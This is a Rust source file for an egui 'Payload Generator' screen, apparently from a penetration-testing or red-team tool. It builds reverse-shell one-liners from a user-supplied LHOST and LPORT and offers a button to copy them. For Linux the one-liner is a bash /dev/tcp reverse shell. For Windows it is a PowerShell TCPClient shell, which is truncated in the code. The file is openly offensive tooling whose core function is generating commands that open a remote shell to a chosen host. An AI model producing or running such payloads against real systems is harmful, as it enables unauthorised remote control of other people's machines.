use crate::state::AppState;
use egui::Ui;
use std::sync::Arc;
use tokio::runtime::Runtime;

pub struct PayloadsView;

impl PayloadsView {
    pub fn render(ui: &mut Ui, state: &mut AppState, _rt: &Arc<Runtime>) {
        ui.heading("Payload Generator");
        ui.label("Generate payloads for various operating systems");
        ui.add_space(20.0);
        
        egui::Frame::group(ui.style())
            .fill(egui::Color32::from_rgb(17, 17, 17))
            .show(ui, |ui| {
                ui.set_min_width(600.0);
                
                ui.heading("Configuration");
                ui.separator();
                ui.add_space(10.0);
                
                ui.horizontal(|ui| {
                    ui.label("OS Type:");
                    ui.radio_value(&mut state.payload_os, "Linux".to_string(), "Linux");
                    ui.radio_value(&mut state.payload_os, "Windows".to_string(), "Windows");
                });
                
                ui.add_space(10.0);
                
                ui.horizontal(|ui| {
                    ui.label("LHOST:");
                    ui.text_edit_singleline(&mut state.payload_lhost);
                });
                
                ui.add_space(5.0);
                
                ui.horizontal(|ui| {
                    ui.label("LPORT:");
                    ui.text_edit_singleline(&mut state.payload_lport);
                });
                
                ui.add_space(20.0);
                ui.heading("Generated Payload");
                ui.separator();
                
                let payload = if state.payload_os == "Linux" {
                    format!("bash -c 'bash -i >& /dev/tcp/{}/{} 0>&1'", state.payload_lhost, state.payload_lport)
                } else {
                    format!(
                        "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('{}',{});...\"",
                        state.payload_lhost, state.payload_lport
                    )
                };
                
                egui::Frame::none()
                    .fill(egui::Color32::BLACK)
                    .inner_margin(10.0)
                    .show(ui, |ui| {
                        ui.add(
                            egui::TextEdit::multiline(&mut payload.as_str())
                                .font(egui::TextStyle::Monospace)
                                .desired_width(f32::INFINITY)
                        );
                    });
                
                ui.add_space(10.0);
                
                if ui.button("📋 Copy to Clipboard").clicked() {
                    ui.output_mut(|o| o.copied_text = payload);
                }
            });
    }
}
